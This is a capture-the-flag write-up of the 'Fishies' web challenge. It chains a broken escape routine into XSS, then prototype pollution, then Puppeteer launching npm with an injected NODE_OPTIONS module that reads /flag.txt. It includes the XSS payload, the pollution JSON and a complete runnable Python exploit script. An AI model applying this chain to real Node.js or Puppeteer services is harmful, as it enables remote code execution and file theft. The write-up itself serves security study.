# Fishies

**Platypwn 2026**

**Category:** Web  
**Challenge:** Fishies

### Overview

Fish Pond lets users add ASCII fish and report them for review. Reporting a fish launches a Puppeteer browser with an administrator cookie and opens the fish page. I chained a broken HTML escape routine, an unsafe recursive merge, and inherited Puppeteer launch options to read `/flag.txt`.

The exploit chain is:

```text
Fish markup injection
    → XSS in the administrator's browser
    → prototype pollution in the Node.js process
    → Puppeteer launches npm with attacker-controlled NODE_OPTIONS
    → Node.js reads /flag.txt and posts it back as a fish
```

### The XSS

The fish page places the submitted ASCII inside a `<pre>` element in a `<template>`. Its custom `escape()` function tries to replace `<` and `>`, but it edits the string while iterating with indices from the original string. I used a crafted sequence of tags to break out of the `<pre>` and `<template>` and place a script in the document:

```text
<</pre x=<><</section x=<><</template x=<><<script x=<>
```

When a fish is reported, the bot visits its hash URL with the administrator cookie. That gave my injected script access to the admin-only fish data endpoint.

One detail matters: the escape routine also changes `>` characters inside JavaScript to `&gt;`. Character references are not decoded inside a script element, so arrow functions become invalid JavaScript (`=&gt;`). I used regular `function` syntax and avoided literal angle brackets in the script body.

### Prototype pollution

The admin endpoint merges incoming fish data recursively:

```js
function combine(target, source) {
  if (!obj(target) || !obj(source)) return target;
  for (const key of Object.keys(source)) {
    if (obj(source[key])) {
      if (!target[key]) target[key] = {};
      combine(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

It does not reject `__proto__`. I used a JSON body containing that key to make `combine()` recurse into the target object's prototype. Since `fishData` is stored server-side, the pollution affects the Node.js process, not just the browser page.

### Turning pollution into code execution

The review handler launches Puppeteer with fixed Chrome arguments. However, Puppeteer also reads launch options such as `executablePath` and `env`. Those missing own properties can be resolved through the polluted `Object.prototype`.

I set the inherited `executablePath` to `/usr/local/bin/npm` and `env` to a dictionary containing `PATH`, `HOME`, and `NODE_OPTIONS`. The latter carries a fully percent-encoded `--import=data:text/javascript,` URL. The **Complete exploit** section below builds the exact value programmatically rather than using an abbreviated placeholder.

I first tried `node` as the executable, but that failed: Node treated Chrome's launch arguments as invalid Node options. The npm launcher runs a Node script first, then passes along its arguments. Node processes `NODE_OPTIONS` before that script, so the `--import` data URL executes before npm handles the Chrome arguments.

### Reading the flag

I used the imported module to read `/flag.txt` through Node's filesystem API and post the value to the local fish API:

```js
import fs from 'node:fs';

const value = fs.readFileSync('/flag.txt', 'utf8').trim();

await fetch('http://127.0.0.1:80/api/fish', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({ascii: 'FLAG:' + value, fishData: {}})
});
```

Two reviews were necessary. I reported the XSS fish first to pollute the server-side prototype. I then triggered another review so the next Puppeteer launch would inherit `executablePath` and `env`. The npm process loaded my module through `NODE_OPTIONS`, and the flag appeared in a new fish entry.

### Complete exploit

The following integrated Python script reconstructs the exploit from the retained payload components. It is not a verbatim copy of the original terminal session. It constructs the complete JavaScript preload module and `NODE_OPTIONS` value at runtime, with no abbreviated payloads. The script requires `requests` (`python3 -m pip install requests`). Set the `FISHIES_URL` environment variable to an authorized challenge instance URL before running it. The optional `FISHIES_SECOND_FISH_ID` variable selects an existing fish for the second review (default: `1`).

```bash
python3 - <<'PY'
import html
import json
import os
import re
import time
from urllib.parse import quote

import requests

BASE = os.environ.get('FISHIES_URL', '').rstrip('/')
if not BASE.startswith(('http://', 'https://')):
    raise SystemExit('Set FISHIES_URL to the authorized challenge instance URL')
second_fish_id = os.environ.get('FISHIES_SECOND_FISH_ID', '1')
if not second_fish_id.isdecimal():
    raise SystemExit('FISHIES_SECOND_FISH_ID must be a numeric fish ID')
s = requests.Session()
s.trust_env = False

# Complete preload module: reads the flag and posts it back as a fish.
module = """import fs from 'node:fs';
const value = fs.readFileSync('/flag.txt', 'utf8').trim();
await fetch('http://127.0.0.1:80/api/fish', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({ascii: 'FLAG:' + value, fishData: {}})
});
"""
node_options = '--import=data:text/javascript,' + quote(module, safe='')

# Keep __proto__ as a literal own property in the serialized JSON.
pollution = json.dumps({
    '__proto__': {
        'executablePath': '/usr/local/bin/npm',
        'env': {
            'PATH': '/usr/local/bin:/usr/bin:/bin',
            'HOME': '/tmp',
            'NODE_OPTIONS': node_options,
        },
    },
    'hue': 731,
}, separators=(',', ':'))

# Script-element JavaScript avoids arrows (>) corrupted by escape().
js = (
    "fetch('/api/admin/fish/'+location.hash.slice(5)"
    "+'/fishData',{method:'PATCH',"
    "headers:{'Content-Type':'application/json'},"
    'body:' + json.dumps(pollution) + '})'
)

payload = (
    '<</pre x=<><</section x=<><</template x=<><<script x=<>'
    + js
    + '</script x=<'
)

def fish_hue(page, fish_id):
    anchor = re.search(
        r'<a\b(?=[^>]*href="#fish' + str(fish_id) + r'")[^>]*>', page
    )
    if anchor:
        match = re.search(r'--hue:(\d+)', anchor.group())
        if match:
            return int(match.group(1))
    return None

print('=== f0rk(3); | FISHIES | COMPLETE EXPLOIT ===', flush=True)
print('[TARGET]', BASE, flush=True)
print('[NODE_OPTIONS BYTES]', len(node_options), flush=True)
print('[XSS PAYLOAD BYTES]', len(payload), flush=True)

r = s.post(BASE + '/api/fish', json={
    'ascii': payload, 'fishData': {'hue': 190},
}, timeout=15)
r.raise_for_status()
fish_id = r.json()['id']
print('[FISH]', fish_id, flush=True)

r = s.post(BASE + f'/api/fish/{fish_id}/report', timeout=15)
print('[FIRST REPORT]', r.status_code, r.text[:150], flush=True)
r.raise_for_status()

for _ in range(30):
    time.sleep(1)
    page = s.get(BASE + '/', timeout=12).text
    if fish_hue(page, fish_id) == 731:
        print('[GO] ADMIN PATCH CONFIRMED', flush=True)
        break
else:
    raise SystemExit('[HOLD] Admin PATCH not confirmed; second review skipped')

# A fresh Puppeteer launch now consumes the inherited properties.
r = s.post(BASE + f'/api/fish/{second_fish_id}/report', timeout=15)
print('[SECOND REPORT]', r.status_code, r.text[:150], flush=True)
r.raise_for_status()

for _ in range(45):
    time.sleep(2)
    page = s.get(BASE + '/', timeout=12).text
    texts = re.findall(
        r'<pre class="fish-detail__ascii">(.*?)</pre>', page, re.S
    )
    for raw in texts:
        value = html.unescape(raw).strip()
        match = re.search(r'FLAG:(PP\{[^}\r\n]+\})', value)
        if match:
            print('[SOLVED] FLAG:', match.group(1), flush=True)
            raise SystemExit(0)

print('[HOLD] Flag fish not found; inspect review logs')
PY
```

The first reported fish delivers the XSS and pollutes the Node.js prototype. The next review triggers a new Puppeteer launch, causing the inherited options to run npm and load the flag-reading module. The hue change is a check that the administrator's PATCH took effect; the new `FLAG:` fish is the result of the second stage. The script assumes that the second fish ID exists and that the original application endpoints are still available.

### Flag

```text
PP{h1jack1ng_th3_d3bugg3r_w1th_f1sh13s::enPnlILg5WTd}
```

### Takeaway

The key issue was the trust boundary between untrusted fish data and Puppeteer configuration. Once the recursive merge polluted `Object.prototype`, options that the review handler never explicitly set could still influence which executable Puppeteer launched and which environment it inherited. Filtering only the visible HTML input was not enough; the server also needed to keep user-controlled data out of prototype chains and process-launch settings.
